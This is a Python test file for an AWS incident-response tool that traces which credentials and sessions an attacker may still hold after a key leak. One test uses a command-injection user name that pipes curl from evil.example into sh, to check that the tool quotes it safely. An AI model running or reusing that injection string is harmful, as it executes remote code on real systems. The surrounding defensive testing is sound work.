"""One rule of AWS for each test. The emulator does not know most of these, so the source stands with the test."""

import gzip
import json
import shlex
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

from stillopen.cli import main
from stillopen.logs import event, read, when
from stillopen.policy import denies, trusted
from stillopen.report import data, text
from stillopen.trace import Trace

A = "111122223333"
LEAKED = "AKIALEAKED"
START = datetime(2026, 3, 3, 2, 0, tzinfo=UTC)
USER = f"arn:aws:iam::{A}:user/ci"
ADMIN = f"arn:aws:iam::{A}:user/admin"


def clock(minutes: float) -> str:
    return f"{START + timedelta(minutes=minutes):%Y-%m-%dT%H:%M:%SZ}"


def call(minute: float, name: str, ask: Any = None, answer: Any = None, by: str = LEAKED, **more: Any) -> dict[str, Any]:
    source = more.pop("source", "iam")
    user = {"type": "IAMUser", "arn": USER if by == LEAKED else ADMIN, "accountId": A, "accessKeyId": by}
    user.update(more.pop("user", {}))
    return {
        "eventTime": clock(minute),
        "eventSource": f"{source}.amazonaws.com",
        "eventName": name,
        "userIdentity": user,
        "requestParameters": ask,
        "responseElements": answer,
        "recipientAccountId": A,
        "eventID": f"{name}-{minute}-{by}",
        "readOnly": False,
        **more,
    }


def credentials(key: str, minute: float, hours: float) -> dict[str, Any]:
    end = START + timedelta(minutes=minute, hours=hours)
    return {"accessKeyId": key, "expiration": f"{end:%b} {end.day}, {end:%Y, %I:%M:%S %p}"}


def assumed(minute: float, role: str, key: str, hours: float = 1, by: str = LEAKED, **more: Any) -> dict[str, Any]:
    arn = f"arn:aws:sts::{A}:assumed-role/{role}/x"
    ask = {"roleArn": f"arn:aws:iam::{A}:role/{role}", "roleSessionName": "x"}
    answer = {"credentials": credentials(key, minute, hours), "assumedRoleUser": {"arn": arn}}
    return call(minute, "AssumeRole", ask, answer, by, source="sts", **more)


def as_role(role: str, start: float, name: str = "x") -> dict[str, Any]:
    return {
        "type": "AssumedRole",
        "arn": f"arn:aws:sts::{A}:assumed-role/{role}/{name}",
        "sessionContext": {
            "sessionIssuer": {"arn": f"arn:aws:iam::{A}:role/{role}"},
            "attributes": {"creationDate": clock(start)},
        },
    }


def trace(*records: dict[str, Any], minute: float | None = None, **more: Any) -> Trace:
    events = sorted((found for record in records if (found := event(record))), key=lambda item: item.time)
    now = START + timedelta(minutes=minute) if minute is not None else None
    return Trace(events, [LEAKED], now=now, **more)


def states(found: Trace) -> dict[str, str]:
    return {door.name: found.status(door) for door in found.doors.values()}


DELETED = call(30, "DeleteAccessKey", {"userName": "ci", "accessKeyId": LEAKED}, by="AKIAADMIN")
FEDERATED = call(1, "GetFederationToken", {"name": "f"}, {"credentials": credentials("ASIAFED", 1, 12)}, source="sts")


# Sessions
# https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_temp_control-access_disable-perms.html


def test_a_session_outlives_the_key_that_made_it() -> None:
    found = trace(FEDERATED, assumed(2, "deploy", "ASIAROLE", hours=2), DELETED)
    assert states(found) == {LEAKED: "closed", "ASIAFED": "open", "ASIAROLE": "open"}


def test_a_session_ends_when_it_runs_out() -> None:
    records = (assumed(0, "deploy", "ASIAROLE", hours=1), DELETED)
    assert states(trace(*records, minute=59.9))["ASIAROLE"] == "open"
    assert states(trace(*records, minute=60))["ASIAROLE"] == "expired"


def test_what_a_session_makes_belongs_to_the_attacker_too() -> None:
    found = trace(
        assumed(1, "deploy", "ASIA1"),
        assumed(2, "admin", "ASIA2", by="ASIA1", user=as_role("deploy", 1)),
        call(3, "CreateAccessKey", {"userName": "ann"}, {"accessKey": {"accessKeyId": "AKIANEW"}}, "ASIA2"),
    )
    assert states(found)["AKIANEW"] == "open"
    assert "by way of AKIALEAKED > ASIA1 > ASIA2" in text(found, 3)


def revoke(minute: float, before: float, target: str = "role", name: str = "deploy") -> dict[str, Any]:
    condition = {"DateLessThan": {"aws:TokenIssueTime": clock(before)}}
    statement = {"Effect": "Deny", "Action": ["*"], "Resource": ["*"], "Condition": condition}
    ask = {
        f"{target}Name": name,
        "policyName": "AWSRevokeOlderSessions",
        "policyDocument": json.dumps({"Statement": [statement]}),
    }
    return call(minute, f"Put{target.title()}Policy", ask, by="AKIAADMIN")


def test_revoking_ends_the_sessions_from_before_and_no_later_ones() -> None:
    found = trace(assumed(1, "deploy", "ASIAOLD"), revoke(10, before=10), assumed(20, "deploy", "ASIANEW"))
    assert states(found) == {LEAKED: "open", "ASIAOLD": "blocked", "ASIANEW": "open"}


def test_revoking_for_a_user_stops_the_federated_session_and_not_the_key() -> None:
    found = trace(FEDERATED, revoke(10, before=10, target="user", name="ci"))
    assert states(found) == {LEAKED: "open", "ASIAFED": "blocked"}


def test_the_session_of_a_deleted_role_is_dead_even_if_the_role_is_made_again() -> None:
    delete = call(5, "DeleteRole", {"roleName": "deploy"}, by="AKIAADMIN")
    again = call(6, "CreateRole", {"roleName": "deploy", "assumeRolePolicyDocument": "{}"}, by="AKIAADMIN")
    assert states(trace(assumed(1, "deploy", "ASIAROLE"), delete, again))["ASIAROLE"] == "closed"


def test_nothing_can_be_denied_to_the_root_user() -> None:
    root = {"type": "Root", "arn": f"arn:aws:iam::{A}:root"}
    made = {"credentials": credentials("ASIAROOT", 1, 1)}
    found = trace(call(1, "GetSessionToken", {}, made, source="sts", user=root), DELETED)
    assert states(found)["ASIAROOT"] == "open"
    assert "Nothing can take rights away from the root user" in text(found, 2)
    assert "put-root-policy" not in text(found, 2)


def test_the_console_changes_the_key_and_the_session_is_recognised_by_its_start() -> None:
    # https://www.wiz.io/blog/aws-console-session-traceability-how-attackers-obfuscate-identity-through-aws-console
    made = {"accessKey": {"accessKeyId": "AKIANEW"}}
    other = call(9, "CreateAccessKey", {"userName": "ann"}, made, "ASIACONSOLE", user=as_role("deploy", 1))
    assert "AKIANEW" in states(trace(assumed(1, "deploy", "ASIAROLE"), other))
    later = call(9, "CreateAccessKey", {"userName": "ann"}, made, "ASIACONSOLE", user=as_role("deploy", 2))
    assert "AKIANEW" not in states(trace(assumed(1, "deploy", "ASIAROLE"), later))


# The console


def test_somebody_signs_in_with_the_password_that_the_attacker_set() -> None:
    ann = {"arn": f"arn:aws:iam::{A}:user/ann", "accessKeyId": ""}
    good = {"ConsoleLogin": "Success"}
    before = call(1, "ConsoleLogin", None, good, source="signin", user=ann)
    set_it = call(2, "UpdateLoginProfile", {"userName": "ann"})
    failed = call(3, "ConsoleLogin", None, {"ConsoleLogin": "Failure"}, source="signin", user=ann)
    login = call(4, "ConsoleLogin", None, good, source="signin", user=ann)
    gone = call(5, "DeleteLoginProfile", {"userName": "ann"}, by="AKIAADMIN")
    found = trace(before, set_it, failed, login, gone)
    # Without the password nobody can sign in again. The session that was running goes on.
    assert states(found) == {LEAKED: "open", "ann": "closed", "console, since 2026-03-03 02:04:00": "open"}


def test_a_changed_login_profile_does_not_prove_a_new_password() -> None:
    reset = call(5, "UpdateLoginProfile", {"userName": "ann", "passwordResetRequired": True}, by="AKIAADMIN")
    assert states(trace(call(2, "CreateLoginProfile", {"userName": "ann"}), reset))["ann"] == "check"


# Roles that let strangers in


def lets_in(minute: float, *who: str, by: str = LEAKED) -> dict[str, Any]:
    document = {"Statement": {"Effect": "Allow", "Principal": {"AWS": list(who)}, "Action": "sts:AssumeRole"}}
    return call(minute, "UpdateAssumeRolePolicy", {"roleName": "deploy", "policyDocument": json.dumps(document)}, by=by)


STRANGER = {"type": "AWSAccount", "accountId": "999988887777", "arn": "arn:aws:iam::999988887777:user/eve"}


def test_a_stranger_who_uses_the_open_role_is_the_attacker() -> None:
    came = assumed(5, "deploy", "ASIASTRANGER", by="AKIAELSEWHERE", user=STRANGER)
    open_role = lets_in(2, "999988887777", ADMIN)
    found = trace(open_role, came, assumed(6, "deploy", "ASIAADMIN", by="AKIAADMIN"))
    assert states(found) == {LEAKED: "open", "deploy": "open", "ASIASTRANGER": "open"}
    closed = trace(open_role, lets_in(3, ADMIN, by="AKIAADMIN"), came)
    assert states(closed) == {LEAKED: "open", "deploy": "closed"}


def test_who_was_let_in_before_is_not_the_work_of_the_attacker() -> None:
    before = lets_in(1, "444455556666", by="AKIAADMIN")
    found = trace(before, lets_in(2, "444455556666", "arn:aws:iam::999988887777:root"))
    assert found.doors["trust", A, "deploy"].principals == {"arn:aws:iam::999988887777:root"}


def test_a_role_open_to_everybody_does_not_make_colleagues_suspects() -> None:
    found = trace(lets_in(2, "*"), assumed(6, "deploy", "ASIAADMIN", by="AKIAADMIN"))
    assert "ASIAADMIN" not in states(found)


def test_letting_in_the_own_account_needs_a_look() -> None:
    assert states(trace(lets_in(2, f"arn:aws:iam::{A}:root")))["deploy"] == "check"


# Machines and functions


def started(minute: float) -> dict[str, Any]:
    ask = {"iamInstanceProfile": {"name": "web"}}
    return call(minute, "RunInstances", ask, {"instancesSet": {"items": [{"instanceId": "i-1"}]}}, source="ec2")


def taken(minute: float, service: str, role: str, name: str, key: str) -> dict[str, Any]:
    """How a machine or a function gets its rights. AWS leaves the ARN of the session out here."""
    ask = {"roleArn": f"arn:aws:iam::{A}:role/{role}", "roleSessionName": name}
    record = call(minute, "AssumeRole", ask, {"credentials": credentials(key, minute, 6)}, source="sts")
    record["userIdentity"] = {"type": "AWSService", "invokedBy": f"{service}.amazonaws.com"}
    return record


def test_the_rights_of_a_machine_outlive_the_machine() -> None:
    stop = call(9, "TerminateInstances", {"instancesSet": {"items": [{"instanceId": "i-1"}]}}, source="ec2", by="AKIAADMIN")
    found = trace(started(1), taken(2, "ec2", "web", "i-1", "ASIAWEB"), stop)
    assert states(found) == {LEAKED: "open", "i-1": "closed", "ASIAWEB": "open"}


def test_a_command_on_a_machine_exposes_the_session_it_already_had() -> None:
    command = call(5, "SendCommand", {"instanceIds": ["i-1"]}, {"command": {}}, source="ssm")
    found = trace(taken(2, "ec2", "web", "i-1", "ASIAWEB"), taken(2, "ec2", "web", "i-2", "ASIAOTHER"), command)
    assert states(found) == {LEAKED: "open", "i-1": "check", "ASIAWEB": "open"}
    assert "terminate-instances" not in text(found, 3)


def test_a_function_is_recognised_by_its_role() -> None:
    role = {"role": f"arn:aws:iam::{A}:role/fn"}
    code = call(
        1,
        "UpdateFunctionCode20150331v2",
        {"functionName": f"arn:aws:lambda:eu-west-1:{A}:function:pay:3"},
        role,
        source="lambda",
    )
    found = trace(code, taken(2, "lambda", "fn", "awslambda_7_2026", "ASIAFN"))
    assert states(found) == {LEAKED: "open", "pay": "open", "ASIAFN": "open"}
    assert "delete-function" not in text(found, 2)
    ours = call(5, "UpdateFunctionCode20150331v2", {"functionName": "pay"}, role, source="lambda", by="AKIAADMIN")
    assert states(trace(code, ours))["pay"] == "closed"


# Whose call it was


def test_calls_of_the_rightful_owner_can_be_told_apart() -> None:
    def key(minute: float, name: str, ip: str) -> dict[str, Any]:
        made = {"accessKey": {"accessKeyId": name}}
        return call(minute, "CreateAccessKey", {"userName": "ann"}, made, sourceIPAddress=ip)

    records = key(1, "AKIA1", "198.51.100.7"), key(5, "AKIA2", "203.0.113.9"), key(6, "AKIA3", "198.51.100.7")
    assert set(states(trace(*records))) == {LEAKED, "AKIA1", "AKIA2", "AKIA3"}
    assert set(states(trace(*records, since=START + timedelta(minutes=2)))) == {LEAKED, "AKIA2", "AKIA3"}
    assert set(states(trace(*records, our_ips=["203.0.113.0/24"]))) == {LEAKED, "AKIA1", "AKIA3"}


def test_a_refused_call_opens_nothing() -> None:
    found = trace(call(1, "CreateLoginProfile", {"userName": "ann"}, errorCode="AccessDenied"))
    assert states(found) == {LEAKED: "open"}
    assert found.refused == {"CreateLoginProfile": 1}


def test_within_one_second_a_credential_is_made_before_it_is_used() -> None:
    made = {"accessKey": {"accessKeyId": "AKIANEW"}}
    use = assumed(1, "deploy", "ASIAROLE", by="AKIANEW", user={"arn": f"arn:aws:iam::{A}:user/ann"})
    again = assumed(1, "admin", "ASIAROLE2", by="ASIAROLE", user=as_role("deploy", 1))
    found = trace(again, use, call(1, "CreateAccessKey", {"userName": "ann"}, made))
    assert set(states(found)) == {LEAKED, "AKIANEW", "ASIAROLE", "ASIAROLE2"}


def test_calls_that_the_tool_does_not_follow_are_named() -> None:
    policy = call(1, "PutBucketPolicy", {"bucketName": "b"}, source="s3")
    login = call(2, "CreateUser", {"userName": "eve"}, source="transfer")  # not the CreateUser of IAM
    assert trace(policy, login).not_understood == {"s3:PutBucketPolicy": 1, "transfer:CreateUser": 1}


# Policies


def test_only_a_deny_of_everything_counts() -> None:
    def deny(**more: Any) -> dict[str, Any]:
        return {"Statement": [{"Effect": "Deny", "Action": "*", "Resource": "*", **more}]}

    assert denies(deny()) == "everything"
    assert denies(deny(Action="s3:*")) is None
    assert denies(deny(Resource="arn:aws:s3:::b")) is None
    assert denies(deny(Condition={"IpAddress": {"aws:SourceIp": "10.0.0.0/8"}})) is None
    two = {"DateLessThan": {"aws:TokenIssueTime": clock(1)}, "Bool": {"aws:MultiFactorAuthPresent": "false"}}
    assert denies(deny(Condition=two)) is None
    assert denies("not a policy") is None


def test_who_a_trust_policy_lets_in() -> None:
    def allow(**more: Any) -> dict[str, Any]:
        return {"Statement": {"Effect": "Allow", "Action": "sts:AssumeRole", **more}}

    assert trusted(allow(Principal="*")) == {"*"}
    assert trusted(allow(NotPrincipal={"AWS": USER})) == {"*"}
    assert trusted(allow(Principal={"Service": "ec2.amazonaws.com"})) == set()
    assert trusted(allow(Principal={"AWS": A})) == trusted(allow(Principal={"AWS": f"arn:aws:iam::{A}:root"}))
    assert trusted("%7B%22Statement%22%3A%5B%7B%22Effect%22%3A%22Allow%22%2C%22Principal%22%3A%22*%22%7D%5D%7D") == {"*"}


# Files, and a log that is hostile


def test_every_usual_shape_of_a_log_is_read(tmp_path: Path) -> None:
    record = call(1, "CreateUser", {"userName": "x"})
    (tmp_path / "a.json").write_text(json.dumps({"Records": [record]}))
    (tmp_path / "b.json.gz").write_bytes(gzip.compress(json.dumps({"Records": [{**record, "eventID": "2"}]}).encode()))
    lookup = {"Events": [{"EventId": "3", "CloudTrailEvent": json.dumps({**record, "eventID": "3"})}]}
    (tmp_path / "c.json").write_text(json.dumps(lookup))
    lines = [json.dumps({**record, "eventID": "4"}), "", json.dumps({"result": {**record, "eventID": "5"}})]
    (tmp_path / "d.jsonl").write_text("\n".join(lines))
    (tmp_path / "twice.json").write_text(json.dumps([record]))
    events, unread = read([tmp_path])
    assert ({item.id for item in events}, len(events), unread) == ({record["eventID"], "2", "3", "4", "5"}, 5, [])


def test_times_as_aws_writes_them() -> None:
    expected = datetime(2024, 7, 31, 20, 7, 33, tzinfo=UTC)
    for written in ("Jul 31, 2024, 8:07:33 PM", "Jul 31, 2024 8:07:33\u202fPM", "2024-07-31T20:07:33Z", 1722456453):
        assert when(written) == expected
    assert when("yesterday") is None


def test_a_name_from_the_log_can_neither_run_nor_move_the_cursor() -> None:
    evil = "x; curl evil.example | sh #\x1b[2J"
    made = {"accessKey": {"accessKeyId": "AKIANEW"}}
    output = text(trace(call(1, "CreateAccessKey", {"userName": evil}, made)), 1)
    assert "\x1b" not in output
    command = next(line for line in output.splitlines() if "close it" in line and "AKIANEW" in line).split("close it: ")[1]
    assert shlex.split(command)[4] == evil.replace("\x1b", "?")


def test_the_revoking_command_is_a_policy_that_this_tool_understands() -> None:
    command = data(trace(assumed(1, "deploy", "ASIAROLE")), 1)["doors"][1]["close_with"]
    document = shlex.split(command.replace("$(date -u +%Y-%m-%dT%H:%M:%SZ)", clock(9)))[-1]
    assert denies(document) == START + timedelta(minutes=9)


def test_exit_status(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    file = tmp_path / "log.json"
    file.write_text(json.dumps([call(1, "ListUsers"), DELETED]))
    assert main([str(file), "--key", LEAKED]) == 0
    assert "Nothing that this log shows is still open" in capsys.readouterr().out
    assert main([str(file), "--key", LEAKED, "--now", clock(10), "--json"]) == 1
    assert json.loads(capsys.readouterr().out)["doors"][0]["status"] == "open"
    assert main([str(file), "--key", "AKIAUNKNOWN"]) == 2
    (tmp_path / "broken.json").write_text("{")
    assert main([str(tmp_path), "--key", LEAKED]) == 2  # a part of the log is missing: no all-clear
    assert "broken.json" in capsys.readouterr().err
